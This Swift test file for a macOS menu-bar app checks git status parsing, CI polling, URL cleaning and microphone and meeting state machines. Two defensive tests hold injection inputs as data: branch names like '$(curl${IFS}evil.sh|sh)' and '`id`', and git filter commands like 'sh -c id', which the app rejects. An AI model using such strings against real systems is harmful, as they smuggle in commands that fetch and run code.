import Foundation
@testable import StableBar
import Testing

// MARK: The project in front

@Test func theProjectFolderComesFromTheWindowsDocumentOrItsTitle() {
    let home = "/Users/ada"
    #expect(ProjectFolder.candidate(document: "file:///Users/ada/code/bar/Sources/App.swift", title: nil, home: home)
        == URL(filePath: "/Users/ada/code/bar/Sources/App.swift"))
    // Terminal names its working directory with a trailing slash.
    #expect(ProjectFolder.candidate(document: "file:///Users/ada/code/my%20bar/", title: "zsh", home: home)
        == URL(filePath: "/Users/ada/code/my bar/", directoryHint: .isDirectory))
    #expect(ProjectFolder.candidate(document: nil, title: "~/code/bar", home: home) == URL(filePath: "/Users/ada/code/bar"))
    #expect(ProjectFolder.candidate(document: "", title: "ada@mac: ~/code/bar — zsh", home: home) == URL(filePath: "/Users/ada/code/bar"))
    #expect(ProjectFolder.candidate(document: nil, title: "vim /tmp/notes.md", home: home) == URL(filePath: "/tmp/notes.md"))
    #expect(ProjectFolder.candidate(document: nil, title: "~", home: home) == URL(filePath: "/Users/ada"))
    // A web page and a title without a path name no folder.
    #expect(ProjectFolder.candidate(document: "https://example.com/a", title: "App.swift — bar", home: home) == nil)
    #expect(ProjectFolder.candidate(document: nil, title: nil, home: home) == nil)
}

@Test func gitStatusReadsTheBranchAndTheChangedFiles() throws {
    let status = try #require(GitStatus(porcelain: """
    # branch.oid 276c3eea1b2c3d4e5f60718293a4b5c6d7e8f901
    # branch.head feat/docked-apps
    # branch.upstream origin/feat/docked-apps
    # branch.ab +2 -1
    1 .M N... 100644 100644 100644 abc def Sources/App.swift
    2 R. N... 100644 100644 100644 abc def R100 New.swift\tOld.swift
    ? notes.txt

    """))
    #expect(status == GitStatus(branch: "feat/docked-apps", commit: "276c3eea1b2c3d4e5f60718293a4b5c6d7e8f901", changes: 3, ahead: 2, behind: 1))
    let detached = try #require(GitStatus(porcelain: "# branch.oid 276c3eea1b2c3d4e\n# branch.head (detached)\n"))
    #expect(detached.branch == "276c3ee" && detached.changes == 0 && detached.ahead == 0)
    let fresh = try #require(GitStatus(porcelain: "# branch.oid (initial)\n# branch.head main\n? a.txt\n"))
    #expect(fresh.branch == "main" && fresh.commit == nil && fresh.changes == 1)
    #expect(GitStatus(porcelain: "") == nil)
}

@Test func onlyABranchThatPastesAsOnePlainWordIsCopied() {
    for name in ["main", "feat/stablebar-audio-docking-palette", "release-2.1", "fix/café", "user@host/x", "v1+build"] {
        #expect(GitStatus.isPlainName(name), "\(name)")
    }
    for name in ["$(curl${IFS}evil.sh|sh)", "a;rm", "`id`", "x&&y", "it's", "a>b", "", "a\tb", "-x", "--upload-pack=touch"] {
        #expect(!GitStatus.isPlainName(name), "\(name)")
    }
}

@Test func aGitHubRemoteNamesItsRepository() {
    for remote in ["git@github.com:stablebox/StableBar.git", "https://github.com/stablebox/StableBar.git",
                   "https://github.com/stablebox/StableBar", "ssh://git@github.com/stablebox/StableBar.git\n"] {
        #expect(GitStatus.gitHubRepository(remote: remote) == "stablebox/StableBar", "\(remote)")
    }
    #expect(GitStatus.gitHubRepository(remote: "git@gitlab.com:team/app.git") == nil)
    #expect(GitStatus.gitHubRepository(remote: "https://github.com/onlyowner") == nil)
}

@Test func ciRunsAddUpToOneState() throws {
    func runs(_ runs: [(String, String, String)]) -> Data {
        let objects = runs.map { #"{"status":"\#($0.0)","conclusion":"\#($0.1)","workflowName":"\#($0.2)","url":"https://github.com/o/r/actions/runs/\#($0.2)"}"# }
        return Data("[\(objects.joined(separator: ","))]".utf8)
    }
    let passed = try #require(CIStatus(runs: runs([("completed", "success", "CI"), ("completed", "skipped", "Screens")])))
    #expect(passed.state == .passed && passed.workflows == ["CI"])
    let running = try #require(CIStatus(runs: runs([("completed", "failure", "Lint"), ("in_progress", "", "CI")])))
    #expect(running.state == .running && running.url?.lastPathComponent == "CI" && running.workflows == ["CI"])
    let failed = try #require(CIStatus(runs: runs([("completed", "success", "CI"), ("completed", "failure", "Lint")])))
    #expect(failed.state == .failed && failed.url?.lastPathComponent == "Lint" && failed.workflows == ["Lint"])
    #expect(CIStatus(runs: runs([])) == nil)
    #expect(CIStatus(runs: runs([("completed", "cancelled", "CI")])) == nil)
    #expect(CIStatus(runs: Data("not json".utf8)) == nil)
}

@Test func gitIsntRunInARepositoryWhoseOwnConfigNamesAFilterCommand() {
    func listing(_ entries: [(String, String)]) -> Data { Data(entries.map { "\($0.0)\0\($0.1)" }.joined(separator: "\0").appending("\0").utf8) }
    let plain = [("global", "user.name\nSam"), ("local", "core.bare\nfalse"), ("local", "remote.origin.url\nhttps://github.com/a/b")]
    #expect(!GitTool.runsCommands(config: listing(plain)))
    #expect(!GitTool.runsCommands(config: listing(plain + [("global", "filter.lfs.process\ngit-lfs filter-process"),
                                                           ("global", "filter.mine.clean\n./tidy")])))
    #expect(!GitTool.runsCommands(config: listing(plain + [("local", "filter.lfs.clean\ngit-lfs clean -- %f"), ("local", "filter.lfs.required\ntrue")])))
    #expect(GitTool.runsCommands(config: listing(plain + [("local", "filter.evil.clean\ntouch /tmp/owned")])))
    #expect(GitTool.runsCommands(config: listing(plain + [("worktree", "Filter.Evil.Process\nsh -c id")])))
    #expect(GitTool.runsCommands(config: listing([("local", "filter.lfs.smudge\ngit-lfs smudge -- %f; id")])))
    // Git LFS's filter runs the extensions and transfer agents the repository names.
    let lfs = [("local", "filter.lfs.process\ngit-lfs filter-process")]
    #expect(!GitTool.runsCommands(config: listing(plain + lfs + [("local", "lfs.url\nhttps://lfs.example.com")])))
    #expect(GitTool.runsCommands(config: listing(plain + lfs + [("local", "lfs.extension.evil.clean\ntouch /tmp/owned %f")])))
    #expect(GitTool.runsCommands(config: listing(plain + lfs + [("worktree", "lfs.customtransfer.evil.path\n/tmp/agent")])))
    #expect(!GitTool.runsCommands(config: listing(plain + [("global", "lfs.extension.mine.clean\n./tidy %f")])))
}

@Test func ciIsAskedForANewProjectAndOtherwiseOnceAMinuteOrEvery15SecondsWhileItRuns() {
    var checks = CICheckStateMachine()
    func project(_ repository: String = "a/b", commit: String = "c1", running: Bool = false, after seconds: Int) -> [CICheckStateMachine.Effect] {
        checks.handle(.project(repository: repository, commit: commit, running: running, sinceAsked: .seconds(seconds)))
    }
    #expect(project(after: 600) == [.ask(repository: "a/b", commit: "c1")])
    #expect(project(after: 30) == [])
    #expect(project(running: true, after: 14) == [])
    #expect(project(running: true, after: 15) == [.ask(repository: "a/b", commit: "c1")])
    #expect(project(after: 59) == [])
    #expect(project(after: 60) == [.ask(repository: "a/b", commit: "c1")])
    #expect(project(commit: "c2", after: 1) == [.ask(repository: "a/b", commit: "c2")])
    // Another clone at the same commit is another repository's CI.
    #expect(project("a/fork", commit: "c2", after: 1) == [.ask(repository: "a/fork", commit: "c2")])
    // A window that shows no project for a moment clears the button, and its project coming back asks again.
    #expect(checks.handle(.none) == [.clear])
    // A watch that starts with CI off clears what the last one showed.
    var fresh = CICheckStateMachine()
    #expect(fresh.handle(.none) == [.clear])
    #expect(project("a/fork", commit: "c2", after: 3) == [.ask(repository: "a/fork", commit: "c2")])
}

// MARK: Browsers

@Test func aCleanLinkLeavesOutTrackingParameters() throws {
    func clean(_ text: String) throws -> (String, Int) {
        let cleaned = CleanURL.clean(try #require(URL(string: text)))
        return (cleaned.url.absoluteString, cleaned.removed)
    }
    #expect(try clean("https://shop.example/item?id=7&utm_source=news&utm_medium=mail&fbclid=abc#reviews")
        == ("https://shop.example/item?id=7#reviews", 3))
    #expect(try clean("https://youtu.be/dQw4w9WgXcQ?si=xyz") == ("https://youtu.be/dQw4w9WgXcQ", 1))
    #expect(try clean("https://example.com/?GCLID=1&_ga=2&mc_eid=3&q=swift") == ("https://example.com/?q=swift", 3))
    #expect(try clean("https://example.com/?%75tm_source=x&q=a%26b") == ("https://example.com/?q=a%26b", 1))
    #expect(try clean("https://github.com/stablebox/StableBar?tab=readme") == ("https://github.com/stablebox/StableBar?tab=readme", 0))
}

@Test func aBrowserIsScriptedAsItsFamilyAllows() {
    #expect(BrowserScripting.family("com.apple.Safari") == .safari)
    #expect(BrowserScripting.family("com.kagi.kagimacOS") == .safari)
    #expect(BrowserScripting.family("com.google.Chrome") == .chromium)
    #expect(BrowserScripting.family("com.ardia.browser") == .chromium)
    #expect(BrowserScripting.family("org.mozilla.firefox") == nil)
    // A quote or backslash in the script stays inside its AppleScript string.
    #expect(BrowserScripting.quoted(#"a "b" \c"#) == #""a \"b\" \\c""#)
}

// MARK: Meetings

@MainActor @Test func theMeetingCountdownReadsTheCalendarsTheCalendarWidgetsRead() throws {
    func calendars(_ providers: String, shown: [String]) throws -> [String] {
        let widgets = shown.map { #"{"id":"\#($0)","type":"provider","provider":"\#($0)","position":"right"}"# }
        return HUDMeeting.calendars(in: try JSONDecoder().decode(Configuration.self, from: Data("""
        {"providers":\(providers),"widgets":[{"id":"clock","type":"text","text":"9:41","position":"right"}\(widgets.map { "," + $0 }.joined())]}
        """.utf8)))
    }
    let work = #""work":{"type":"calendar","calendars":["Work","Team"]}"#, home = #""home":{"type":"calendar","calendars":["Home"]}"#
    #expect(try calendars("{}", shown: []) == [])
    #expect(try calendars("{\(work),\(home)}", shown: ["work", "home"]) == ["Home", "Team", "Work"])
    // A provider no widget shows leaves the calendars alone.
    #expect(try calendars(#"{\#(work),"all":{"type":"calendar"}}"#, shown: ["work"]) == ["Team", "Work"])
    // A calendar widget that names no calendars reads them all.
    #expect(try calendars(#"{\#(work),"all":{"type":"calendar"}}"#, shown: ["work", "all"]) == [])
}

@Test func theMeetingCountdownReadsAgainWhenTheCalendarsChange() {
    var machine = HUDMeetingStateMachine()
    #expect(machine.handle(.calendars(["Work"])) == [])
    #expect(machine.handle(.watch(true)) == [.start(["Work"])])
    #expect(machine.handle(.watch(true)) == [])
    #expect(machine.handle(.calendars(["Work"])) == [])
    // A meeting from a calendar left out goes, and a read for the old choice can't show one.
    #expect(machine.handle(.calendars(["Home"])) == [.stop, .start(["Home"])])
    #expect(machine.handle(.watch(false)) == [.stop])
    #expect(machine.handle(.calendars([])) == [])
    #expect(machine.handle(.watch(true)) == [.start([])])
}

// MARK: The microphone meter

@Test func theMicrophoneMeterAsksOnceThenListensWhileWanted() {
    var machine = HUDMicrophoneStateMachine()
    #expect(machine.handle(.watch(true, .notAsked)) == [.ask])
    #expect(machine.handle(.watch(true, .notAsked)) == [])
    #expect(machine.handle(.answered(granted: true)) == [.start])
    #expect(machine.handle(.started(true)) == [])
    #expect(machine.mode == .listening)
    #expect(machine.handle(.deviceChanged) == [.stop, .start])
    #expect(machine.handle(.started(true)) == [])
    #expect(machine.handle(.watch(false, .allowed)) == [.stop])
    #expect(machine.handle(.deviceChanged) == [])
    // An answer that comes after the call ended starts nothing.
    #expect(machine.handle(.watch(true, .notAsked)) == [.ask])
    #expect(machine.handle(.watch(false, .notAsked)) == [])
    #expect(machine.handle(.answered(granted: true)) == [])
    #expect(machine.mode == .off)
}

@Test func theMicrophoneMeterTriesAgainAfterAFailedStartButNotAfterADenial() {
    var machine = HUDMicrophoneStateMachine()
    #expect(machine.handle(.watch(true, .allowed)) == [.start])
    #expect(machine.handle(.started(false)) == [])
    #expect(machine.mode == .failed)
    #expect(machine.handle(.watch(true, .allowed)) == [.start])
    #expect(machine.handle(.started(true)) == [])
    #expect(machine.handle(.watch(false, .allowed)) == [.stop])

    var denied = HUDMicrophoneStateMachine()
    #expect(denied.handle(.watch(true, .notAsked)) == [.ask])
    #expect(denied.handle(.answered(granted: false)) == [])
    #expect(denied.mode == .denied)
    #expect(denied.handle(.watch(true, .denied)) == [])
    #expect(denied.handle(.watch(false, .denied)) == [])
    // Allowed later in System Settings, the next call starts it, and taken back, the next demand stops it.
    #expect(denied.handle(.watch(true, .allowed)) == [.start])
    #expect(denied.handle(.started(true)) == [])
    #expect(denied.handle(.watch(true, .denied)) == [.stop])
    #expect(denied.mode == .denied)
}

@Test func theMicrophoneMeterRisesAtOnceAndFallsBackToZero() {
    #expect(HUDMicrophone.level(after: 0.2, heard: 0.9) == 0.9)
    #expect(HUDMicrophone.level(after: 0.5, heard: 0.505) == 0.5)
    var level = 1.0
    for _ in 0..<40 { level = HUDMicrophone.level(after: level, heard: 0) }
    #expect(level == 0)
    #expect(HUDMicrophone.level(after: 0.06, heard: 0) == 0)
    #expect(HUDMicrophone.level(after: 0, heard: 0.03) == 0)
    #expect(MicrophoneLevelMeter.lit(0) == 0 && MicrophoneLevelMeter.lit(0.5) == 3 && MicrophoneLevelMeter.lit(1) == 5)
}
